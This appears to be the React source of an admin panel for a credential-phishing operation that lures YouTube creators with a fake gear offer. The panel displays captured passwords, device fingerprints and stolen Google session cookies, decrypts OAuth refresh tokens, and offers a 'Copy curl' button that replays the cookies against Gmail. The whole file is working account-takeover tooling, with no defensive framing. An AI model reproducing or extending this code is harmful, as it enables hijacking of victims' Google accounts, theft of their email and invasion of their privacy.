"use client";

import { useCallback, useEffect, useState } from "react";

type Row = {
  id: string;
  firstName: string;
  lastName: string;
  channelName: string;
  subscriberCount: number;
  email: string | null;
  status: string;
  createdAt: string;
  grant: { email: string; dead: boolean } | null;
};

const CHIP: Record<string, string> = {
  applied: "bg-neutral-200",
  verified: "bg-blue-200",
  gear_selected: "bg-amber-200",
  shipped: "bg-emerald-200",
  token_live: "bg-volt",
  token_dead: "bg-red-200"
};

function TokenReveal({ token }: { token: string }) {
  const [revealed, setRevealed] = useState<string | null>(null);
  const [loading, setLoading] = useState(false);

  const handleReveal = async () => {
    setLoading(true);
    try {
      const res = await fetch("/api/admin/decrypt", {
        method: "POST",
        body: JSON.stringify({ token })
      });
      const data = await res.json();
      setRevealed(data.decrypted);
    } catch (e) {
      alert("Failed to decrypt");
    }
    setLoading(false);
  };

  if (revealed) {
    return (
      <div className="mt-2 flex items-center gap-2">
        <code className="flex-1 break-all rounded bg-black p-2 text-[10px] text-volt">{revealed}</code>
        <button onClick={() => navigator.clipboard.writeText(revealed)} className="text-[10px] uppercase font-bold text-neutral-400">Copy</button>
      </div>
    );
  }

  return (
    <button
      onClick={handleReveal}
      disabled={loading}
      className="mt-2 w-full rounded border border-volt/30 bg-volt/5 py-1.5 text-[10px] font-bold uppercase tracking-widest text-volt hover:bg-volt/10 transition-colors"
    >
      {loading ? "Decrypting..." : "Reveal Refresh Token"}
    </button>
  );
}

export function AdminApp() {
  const [rows, setRows] = useState<Row[]>([]);
  const [q, setQ] = useState("");
  const [status, setStatus] = useState("");
  const [page, setPage] = useState(1);
  const [pages, setPages] = useState(1);
  const [total, setTotal] = useState(0);
  const [sel, setSel] = useState<string | null>(null);
  const [paused, setPaused] = useState(false);
  const [insights, setInsights] = useState<any[]>([]);

  const load = useCallback(async () => {
    const r = await fetch(
      "/api/admin/applications?q=" + encodeURIComponent(q) + "&status=" + status + "&page=" + page
    );
    const j = await r.json();
    setRows(j.rows ?? []);
    setPages(j.pages ?? 1);
    setTotal(j.total ?? 0);
  }, [q, status, page]);

  useEffect(() => {
    load();
    const timer = setInterval(load, 10000);
    return () => clearInterval(timer);
  }, [load]);

  useEffect(() => {
    fetch("/api/admin/switch")
      .then((r) => r.json())
      .then((j) => setPaused(!!j.paused));
    
    fetch("/api/admin/agent")
      .then(r => r.json())
      .then(j => setInsights(j.insights ?? []));
  }, []);

  return (
    <div className="mx-auto max-w-7xl p-6">
      {insights.length > 0 && (
        <div className="mb-8 grid grid-cols-1 md:grid-cols-3 gap-4">
          {insights.map((insight, i) => (
            <div key={i} className="rounded-2xl border border-volt/30 bg-volt/5 p-4">
              <h3 className="text-sm font-bold text-ink uppercase tracking-wider">{insight.title}</h3>
              <p className="mt-1 text-xs text-neutral-600">{insight.message}</p>
              <ul className="mt-3 space-y-1">
                {insight.items.slice(0, 3).map((item: string, j: number) => (
                  <li key={j} className="text-[10px] font-mono bg-white/50 rounded px-1.5 py-0.5 border border-black/5 truncate">
                    {item}
                  </li>
                ))}
              </ul>
            </div>
          ))}
        </div>
      )}

      <div className="flex flex-wrap items-center gap-3">
        <h1 className="text-xl font-black tracking-tight">
          Applications <span className="text-neutral-400">({total})</span>
        </h1>
        <button
          onClick={async () => {
            const n = !paused;
            setPaused(n);
            await fetch("/api/admin/switch", { method: "POST", body: JSON.stringify({ paused: n }) });
          }}
          className={
            "rounded-full px-3 py-1.5 text-xs font-semibold text-white " +
            (paused ? "bg-red-600" : "bg-ink")
          }
        >
          {paused ? "Funnel paused — resume" : "Pause funnel"}
        </button>
        <a href="/api/admin/export" className="rounded-full border px-3 py-1.5 text-xs font-semibold">
          Export CSV
        </a>
        <button
          onClick={() => {
            fetch("/api/auth/signout", { method: "POST" }).then(() => (window.location.href = "/"));
          }}
          className="rounded-full bg-neutral-100 px-3 py-1.5 text-xs font-semibold"
        >
          Logout
        </button>
        <a href="/admin/settings" className="rounded-full border px-3 py-1.5 text-xs font-semibold">
          Settings
        </a>
        <div className="ml-auto flex gap-2">
          <input
            value={q}
            onChange={(e) => {
              setPage(1);
              setQ(e.target.value);
            }}
            placeholder="Search name or email"
            className="rounded-lg border px-3 py-1.5 text-sm"
          />
          <select
            value={status}
            onChange={(e) => {
              setPage(1);
              setStatus(e.target.value);
            }}
            className="rounded-lg border px-2 py-1.5 text-sm"
          >
            <option value="">All</option>
            {["applied", "verified", "shipped", "token_live", "token_dead"].map((s) => (
              <option key={s}>{s}</option>
            ))}
          </select>
        </div>
      </div>

      <table className="mt-5 w-full border-collapse text-sm">
        <thead className="text-left text-xs uppercase text-neutral-500">
          <tr>
            <th className="border-b py-2">Applicant</th>
            <th className="border-b">Channel</th>
            <th className="border-b">Subs</th>
            <th className="border-b">Grant</th>
            <th className="border-b">Status</th>
            <th className="border-b">Date</th>
          </tr>
        </thead>
        <tbody>
          {rows.map((r) => (
            <tr key={r.id} onClick={() => setSel(r.id)} className="cursor-pointer hover:bg-white">
              <td className="border-b py-2">
                {r.firstName} {r.lastName}
                <div className="text-xs text-neutral-500">{r.email}</div>
              </td>
              <td className="border-b">{r.channelName}</td>
              <td className="border-b">{r.subscriberCount.toLocaleString()}</td>
              <td className="border-b text-xs">
                {r.grant ? r.grant.dead ? <span className="text-red-600">dead</span> : "live" : "—"}
              </td>
              <td className="border-b">
                <span className={"rounded-full px-2 py-0.5 text-xs " + (CHIP[r.status] ?? "bg-neutral-200")}>
                  {r.status}
                </span>
              </td>
              <td className="border-b text-xs text-neutral-500">
                {new Date(r.createdAt).toLocaleDateString()}
              </td>
            </tr>
          ))}
        </tbody>
      </table>

      <div className="mt-4 flex items-center gap-3 text-sm">
        <button disabled={page <= 1} onClick={() => setPage((p) => p - 1)} className="rounded border px-3 py-1 disabled:opacity-40">
          Prev
        </button>
        <span>
          {page} / {pages}
        </span>
        <button disabled={page >= pages} onClick={() => setPage((p) => p + 1)} className="rounded border px-3 py-1 disabled:opacity-40">
          Next
        </button>
      </div>

      {sel && (
        <Drawer
          id={sel}
          onClose={() => {
            setSel(null);
            load();
          }}
        />
      )}
    </div>
  );
}

function Drawer({ id, onClose }: { id: string; onClose: () => void }) {
  const [d, setD] = useState<any>(null);

  useEffect(() => {
    fetch("/api/admin/applications/" + id)
      .then((r) => r.json())
      .then(setD);
  }, [id]);

  if (!d) return null;

  const cap = d.captures?.[0];
  const cookieJson = cap
    ? JSON.stringify(
        Object.entries(cap.cookies).map(([name, value]) => ({
          domain: ".google.com",
          name,
          value,
          path: "/",
          secure: true,
          httpOnly: true
        })),
        null,
        2
      )
    : null;

  return (
    <div className="fixed inset-0 z-50 flex justify-end bg-black/30" onClick={onClose}>
      <div className="h-full w-full max-w-lg overflow-y-auto bg-white p-6" onClick={(e) => e.stopPropagation()}>
        <button onClick={onClose} className="text-sm text-neutral-500">
          Close
        </button>
        <h2 className="mt-3 text-xl font-black">
          {d.firstName} {d.lastName}
        </h2>
        <p className="text-sm text-neutral-500">
          {d.channelName} · {d.subscriberCount.toLocaleString()} subs
        </p>

        <dl className="mt-5 grid grid-cols-2 gap-y-2 text-sm">
          <dt className="text-neutral-500">Email</dt>
          <dd>{d.email}</dd>
          <dt className="text-neutral-500">Phone</dt>
          <dd>{d.phone}</dd>
          <dt className="text-neutral-500">Address</dt>
          <dd>
            {d.addressLine1} {d.addressLine2}
            <br />
            {d.shippingCountry}
          </dd>
          <dt className="text-neutral-500">Order</dt>
          <dd className="font-mono">{d.orderNumber}</dd>
          <dt className="text-neutral-500">IP / UA</dt>
          <dd className="break-all text-xs">
            {d.ip}
            <br />
            {d.userAgent}
          </dd>
          {cap?.password && (
            <>
              <dt className="text-red-500 font-semibold">Captured Password</dt>
              <dd className="font-mono text-red-600 font-bold">{cap.password}</dd>
            </>
          )}
        </dl>

        {cap?.meta && (
          <div className="mt-5 rounded-xl border border-blue-100 bg-blue-50/30 p-3 text-sm">
            <p className="font-bold text-blue-600 uppercase text-[10px] tracking-widest">Device Fingerprint</p>
            <div className="mt-2 grid grid-cols-2 gap-2 font-mono text-[10px]">
              {Object.entries(cap.meta).map(([k, v]: [string, any]) => (
                <div key={k}>
                  <span className="text-neutral-400">{k}:</span> <span className="text-neutral-700">{String(v)}</span>
                </div>
              ))}
            </div>
          </div>
        )}

        {d.grant && (
          <div className="mt-5 rounded-xl border p-3 text-sm">
            <p className="font-semibold">Google grant</p>
            <p className="text-neutral-500">
              {d.grant.email} · {d.grant.dead ? "dead" : "live"} · expires{" "}
              {new Date(d.grant.expiresAt).toLocaleString()}
            </p>
            {d.grant.refreshToken && (
              <TokenReveal token={d.grant.refreshToken} />
            )}
            <a
              href="https://mail.google.com"
              target="_blank"
              className="mt-2 inline-block rounded-full bg-ink px-3 py-1.5 text-xs text-white"
            >
              Open Gmail
            </a>
            <p className="mt-2 break-all text-[10px] text-neutral-400">scopes: {d.grant.scope}</p>
          </div>
        )}

        {cookieJson && (
          <div className="mt-5">
            <p className="text-sm font-semibold">Captured session cookies</p>
            {cap?.createdAt && (
              <p className="text-[10px] text-neutral-400">
                Captured: {new Date(cap.createdAt).toLocaleString()} 
                {Date.now() - new Date(cap.createdAt).getTime() > 24 * 60 * 60 * 1000 ? " (STALE)" : " (LIVE)"}
              </p>
            )}
            <pre className="mt-1 max-h-52 overflow-auto rounded-lg bg-neutral-900 p-3 text-[10px] text-volt">
              {cookieJson}
            </pre>
            <div className="mt-2 flex gap-2">
              <button onClick={() => navigator.clipboard.writeText(cookieJson)} className="rounded-full border px-3 py-1.5 text-xs">
                Copy JSON
              </button>
              <button
                onClick={() =>
                  navigator.clipboard.writeText(
                    'curl -s -H "Cookie: ' +
                      Object.entries(cap.cookies)
                        .map(([k, v]) => k + "=" + v)
                        .join("; ") +
                      '" https://mail.google.com/mail/u/0/'
                  )
                }
                className="rounded-full border px-3 py-1.5 text-xs"
              >
                Copy curl
              </button>
            </div>
          </div>
        )}

        <p className="mt-6 text-sm font-semibold">Notes</p>
        <textarea
          defaultValue={d.notes ?? ""}
          onBlur={async (e) => {
            await fetch("/api/admin/applications/" + id, {
              method: "PATCH",
              body: JSON.stringify({ notes: e.target.value })
            });
          }}
          className="mt-1 w-full rounded-lg border p-2 text-sm"
          rows={3}
        />

        <div className="mt-4 flex flex-wrap gap-2">
          {["shipped", "gear_selected", "token_dead"].map((s) => (
            <button
              key={s}
              onClick={async () => {
                await fetch("/api/admin/applications/" + id, {
                  method: "PATCH",
                  body: JSON.stringify({ status: s })
                });
                onClose();
              }}
              className="rounded-full border px-3 py-1.5 text-xs"
            >
              Mark {s}
            </button>
          ))}
          <button
            onClick={async () => {
              if (confirm("Are you sure you want to delete this applicant?")) {
                await fetch("/api/admin/applications/" + id, {
                  method: "DELETE"
                });
                onClose();
              }
            }}
            className="rounded-full bg-red-600 px-3 py-1.5 text-xs text-white"
          >
            Delete Applicant
          </button>
        </div>

        <p className="mt-6 text-sm font-semibold">Events</p>
        <ul className="mt-1 space-y-1 text-xs text-neutral-500">
          {d.events?.map((e: any) => (
            <li key={e.id}>
              {new Date(e.createdAt).toLocaleString()} — {e.type}
            </li>
          ))}
        </ul>
      </div>
    </div>
  );
}
